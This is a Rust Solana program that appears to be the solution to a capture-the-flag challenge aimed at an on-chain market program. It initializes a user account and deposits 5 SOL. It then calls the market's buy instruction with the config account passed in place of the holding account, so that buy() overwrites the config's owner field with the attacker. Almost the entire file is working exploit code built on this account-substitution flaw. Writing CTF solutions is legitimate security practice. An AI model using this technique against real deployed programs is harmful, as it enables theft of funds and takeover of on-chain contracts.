use solana_program::{
    account_info::{next_account_info, AccountInfo},
    entrypoint,
    entrypoint::ProgramResult,
    instruction::{AccountMeta, Instruction},
    program::invoke,
    program_error::ProgramError,
    pubkey::Pubkey,
};

entrypoint!(process_instruction);

fn ix_initialize_user(user_bump: u8, user_id: u32) -> Vec<u8> {
    let mut data = Vec::with_capacity(1 + 1 + 4);
    data.push(1); // ChallengeInstruction::InitializeUser
    data.push(user_bump);
    data.extend_from_slice(&user_id.to_le_bytes());
    data
}

fn ix_deposit(user_bump: u8, amount: u64) -> Vec<u8> {
    let mut data = Vec::with_capacity(1 + 1 + 8);
    data.push(2); // ChallengeInstruction::Deposit
    data.push(user_bump);
    data.extend_from_slice(&amount.to_le_bytes());
    data
}

fn ix_buy(
    user_bump: u8,
    config_bump: u8,
    item_bump: u8,
    item_id: u64,
    treasury_bump: u8,
    holding_bump: u8,
) -> Vec<u8> {
    let mut data = Vec::with_capacity(1 + 1 + 1 + 1 + 8 + 1 + 1);
    data.push(3); // ChallengeInstruction::Buy
    data.push(user_bump);
    data.push(config_bump);
    data.push(item_bump);
    data.extend_from_slice(&item_id.to_le_bytes());
    data.push(treasury_bump);
    data.push(holding_bump);
    data
}

pub fn process_instruction(
    _program_id: &Pubkey,
    accounts: &[AccountInfo],
    _data: &[u8],
) -> ProgramResult {
    let account_iter = &mut accounts.iter();

    // Accounts supplied by solve.py:
    // 0 market program, 1 user signer, 2 user_config PDA, 3 config PDA,
    // 4 shell item PDA, 5 treasury PDA, 6 system program.
    let market_program = next_account_info(account_iter)?;
    let user = next_account_info(account_iter)?;
    let user_config = next_account_info(account_iter)?;
    let config = next_account_info(account_iter)?;
    let shell = next_account_info(account_iter)?;
    let treasury = next_account_info(account_iter)?;
    let system_program = next_account_info(account_iter)?;

    let market = *market_program.key;

    let (user_config_pda, user_bump) =
        Pubkey::find_program_address(&[user.key.as_ref(), b"USER"], &market);
    let (config_pda, config_bump) = Pubkey::find_program_address(&[b"CONFIG"], &market);
    let (shell_pda, shell_bump) = Pubkey::find_program_address(&[b"SHELL"], &market);
    let (treasury_pda, treasury_bump) = Pubkey::find_program_address(&[b"VAULT"], &market);
    let (_real_holding_pda, holding_bump) =
        Pubkey::find_program_address(&[user.key.as_ref(), b"HOLDING", shell.key.as_ref()], &market);

    if *user_config.key != user_config_pda
        || *config.key != config_pda
        || *shell.key != shell_pda
        || *treasury.key != treasury_pda
    {
        return Err(ProgramError::InvalidAccountData);
    }

    // 1) Create user PDA.
    invoke(
        &Instruction {
            program_id: market,
            accounts: vec![
                AccountMeta::new(*user.key, true),
                AccountMeta::new(*user_config.key, false),
                AccountMeta::new_readonly(*system_program.key, false),
            ],
            data: ix_initialize_user(user_bump, 0),
        },
        &[
            user.clone(),
            user_config.clone(),
            system_program.clone(),
            market_program.clone(),
        ],
    )?;

    // 2) Deposit 5 SOL, enough to buy Shell.
    invoke(
        &Instruction {
            program_id: market,
            accounts: vec![
                AccountMeta::new(*user.key, true),
                AccountMeta::new(*user_config.key, false),
                AccountMeta::new_readonly(*system_program.key, false),
            ],
            data: ix_deposit(user_bump, 5_000_000_000),
        },
        &[
            user.clone(),
            user_config.clone(),
            system_program.clone(),
            market_program.clone(),
        ],
    )?;

    // 3) Exploit: pass config as holding. buy() only validates holding PDA when the
    // holding account is empty. Config is non-empty and has the same first fields
    // as Holding, so Holding.owner = user overwrites Config.owner = user.
    invoke(
        &Instruction {
            program_id: market,
            accounts: vec![
                AccountMeta::new(*user.key, true),
                AccountMeta::new(*user_config.key, false),
                AccountMeta::new(*config.key, false),   // system_config
                AccountMeta::new(*treasury.key, false), // treasury
                AccountMeta::new(*config.key, false),   // malicious holding == config
                AccountMeta::new(*shell.key, false),    // item
                AccountMeta::new_readonly(*system_program.key, false),
            ],
            data: ix_buy(user_bump, config_bump, shell_bump, 4919, treasury_bump, holding_bump),
        },
        &[
            user.clone(),
            user_config.clone(),
            config.clone(),
            treasury.clone(),
            config.clone(),
            shell.clone(),
            system_program.clone(),
            market_program.clone(),
        ],
    )?;

    Ok(())
}
